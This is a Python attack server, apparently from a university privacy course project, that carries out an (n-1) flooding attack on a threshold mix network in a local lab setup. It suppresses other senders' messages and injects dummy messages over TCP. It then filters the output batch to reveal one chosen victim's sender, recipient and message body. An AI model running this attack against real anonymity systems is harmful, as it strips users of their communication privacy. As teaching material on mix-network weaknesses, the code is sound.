#!/usr/bin/env python3
"""Attack Server para o ataque (N - 1) em Threshold Mix (Systems Privacy Project 2)."""

import argparse
import json
import socket
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


class N1AttackController:
    def __init__(self, victim: str, threshold: int, mix_host: str, mix_port: int) -> None:
        self.victim = victim
        self.threshold = threshold
        self.mix_host = mix_host
        self.mix_port = mix_port

        self._lock = threading.Lock()
        self.victim_seen = False
        self.flood_started = False
        self.flood_completed = False
        self.dropped_count = 0
        self.forwarded_count = 0
        self.dummy_counter = 0
        self.known_dummy_bodies: set[str] = set()

    def on_message(self, payload: dict) -> str:
        """Processa POST /message e devolve 'forward' ou 'drop'."""
        sender = payload.get("from", "")

        with self._lock:
            if sender == self.victim:
                if not self.victim_seen and not self.flood_completed:
                    self.victim_seen = True
                    print(
                        f"[ATTACK] Mensagem da vítima '{self.victim}' intercetada "
                        f"(id={payload.get('id')}, to={payload.get('to')}) -> forward",
                        flush=True,
                    )
                self.forwarded_count += 1
                return "forward"

            if self.flood_completed:
                self.forwarded_count += 1
                return "forward"

            self.dropped_count += 1
            print(
                f"[ATTACK] Mensagem de '{sender}' suprimida "
                f"(drop #{self.dropped_count}) -> drop",
                flush=True,
            )
            return "drop"

    def should_trigger_flood(self) -> bool:
        """Verifica periodicamente se deve iniciar o flood de (threshold - 1) dummies."""
        with self._lock:
            if self.victim_seen and not self.flood_started and not self.flood_completed:
                self.flood_started = True
                return True
            return False

    def _send_dummy_tcp(self, dummy_sender: str, body: str) -> bool:
        """Abre ligação TCP dedicada ao mix, envia 1 dummy JSONL, lê 'ok' e fecha."""
        wire_msg = {
            "type": "send",
            "from": dummy_sender,
            "to": dummy_sender,
            "body": body,
        }
        raw = (json.dumps(wire_msg, separators=(",", ":")) + "\n").encode("utf-8")

        try:
            with socket.create_connection((self.mix_host, self.mix_port), timeout=5.0) as conn:
                conn.sendall(raw)
                buf = bytearray()
                while not buf.endswith(b"\n"):
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    buf.extend(chunk)

                if not buf:
                    print(f"[!] Sem resposta do mix para dummy '{dummy_sender}'", flush=True)
                    return False

                resp = json.loads(buf.decode("utf-8").strip())
                return resp.get("type") == "ok"
        except (OSError, json.JSONDecodeError, UnicodeDecodeError) as exc:
            print(f"[!] Falha ao enviar dummy '{dummy_sender}' para o mix: {exc}", flush=True)
            return False

    def execute_flood(self) -> None:
        """Envia (threshold - 1) mensagens dummy diretamente para o mix."""
        needed = max(0, self.threshold - 1)

        # Pequena margem para permitir que o proxy conclua o encaminhamento
        # da mensagem da vítima para o mix antes da chegada dos dummies.
        time.sleep(0.15)

        batch_dummies: list[tuple[str, str]] = []
        with self._lock:
            for _ in range(needed):
                idx = self.dummy_counter
                self.dummy_counter += 1
                dummy_name = f"_d{idx}"
                body = f"__dummy_{idx:04d}__{uuid.uuid4().hex[:8]}__"
                self.known_dummy_bodies.add(body)
                batch_dummies.append((dummy_name, body))

        print(
            f"[ATTACK] A injetar {needed} dummies no mix ({self.mix_host}:{self.mix_port})...",
            flush=True,
        )

        acked = 0
        for dummy_name, body in batch_dummies:
            if self._send_dummy_tcp(dummy_name, body):
                acked += 1

        with self._lock:
            self.flood_started = False
            self.flood_completed = True

        print(
            f"[ATTACK] Flood concluído: {acked}/{needed} dummies confirmados pelo mix.",
            flush=True,
        )

    def on_batch(self, batch_payload: dict) -> None:
        """Processa POST /batch subtraindo os corpos dos dummies conhecidos."""
        batch_num = batch_payload.get("batch_number", "?")
        messages = batch_payload.get("messages", [])

        with self._lock:
            known = set(self.known_dummy_bodies)

        remaining = [m for m in messages if m.get("body") not in known]
        dummies_in_batch = len(messages) - len(remaining)

        print(
            f"[BATCH #{batch_num}] Recebidas {len(messages)} mensagens "
            f"({dummies_in_batch} dummies conhecidas, {len(remaining)} restantes).",
            flush=True,
        )

        if len(remaining) == 1:
            msg = remaining[0]
            print("========================================", flush=True)
            print("ATTACK RESULT", flush=True)
            print(f"batch_number : {batch_num}", flush=True)
            print(f"from         : {msg.get('from')}", flush=True)
            print(f"to           : {msg.get('to')}", flush=True)
            print(f"body         : {msg.get('body')}", flush=True)
            print(f"id           : {msg.get('id')}", flush=True)
            print("========================================", flush=True)

            with self._lock:
                for m in messages:
                    self.known_dummy_bodies.discard(m.get("body", ""))
        elif len(remaining) > 1:
            print(
                f"[!] Batch #{batch_num} com múltiplas mensagens não-dummy: {remaining}",
                flush=True,
            )


def build_handler(controller: N1AttackController):
    class AttackHTTPHandler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def _send_json(self, status_code: int, obj: dict) -> None:
            raw = json.dumps(obj).encode("utf-8")
            self.send_response(status_code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_POST(self) -> None:
            try:
                length = int(self.headers.get("Content-Length", "0"))
            except ValueError:
                self._send_json(400, {"error": "Invalid Content-Length"})
                return

            body_bytes = self.rfile.read(length) if length > 0 else b"{}"
            try:
                data = json.loads(body_bytes.decode("utf-8"))
            except (UnicodeDecodeError, json.JSONDecodeError):
                self._send_json(400, {"error": "Invalid JSON"})
                return

            if not isinstance(data, dict):
                self._send_json(400, {"error": "Expected JSON object"})
                return

            if self.path == "/message":
                action = controller.on_message(data)
                self._send_json(200, {"action": action})
            elif self.path == "/batch":
                controller.on_batch(data)
                self._send_json(200, {"status": "ok"})
            else:
                self._send_json(404, {"error": "Not found"})

        def log_message(self, fmt: str, *args) -> None:
            # Mantém o stdout limpo para os logs do ataque e ATTACK RESULT
            return

    return AttackHTTPHandler


def monitor_loop(controller: N1AttackController, poll_interval: float = 0.2) -> None:
    """Ciclo periódico que deteta victim_seen e dispara o flood em background."""
    while True:
        time.sleep(poll_interval)
        if controller.should_trigger_flood():
            threading.Thread(target=controller.execute_flood, daemon=True).start()


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="N-1 Attack Server")
    parser.add_argument("--victim", required=True, help="Utilizador vítima (ex.: alice)")
    parser.add_argument("--threshold", type=int, required=True, help="Threshold N do mix")
    parser.add_argument("--mix-host", default="127.0.0.1", help="Host TCP do mix (default: 127.0.0.1)")
    parser.add_argument("--mix-port", type=int, default=9000, help="Porta TCP do mix (default: 9000)")
    parser.add_argument("--port", type=int, default=8080, help="Porta HTTP do attack server (default: 8080)")
    return parser.parse_args()


def main() -> None:
    args = parse_args()
    if not 1 <= args.port <= 65535 or not 1 <= args.mix_port <= 65535:
        raise SystemExit("As portas devem estar entre 1 e 65535.")
    if args.threshold < 1:
        raise SystemExit("O --threshold deve ser >= 1.")

    controller = N1AttackController(
        victim=args.victim,
        threshold=args.threshold,
        mix_host=args.mix_host,
        mix_port=args.mix_port,
    )

    bg_monitor = threading.Thread(target=monitor_loop, args=(controller,), daemon=True)
    bg_monitor.start()

    server = ThreadingHTTPServer(("127.0.0.1", args.port), build_handler(controller))
    print(f"ATTACK_SERVER_READY: {args.port}", flush=True)
    print(
        f"[*] victim={args.victim} threshold={args.threshold} "
        f"mix={args.mix_host}:{args.mix_port} http=127.0.0.1:{args.port}",
        flush=True,
    )

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] A encerrar attack_server...", flush=True)
    finally:
        server.server_close()


if __name__ == "__main__":
    main()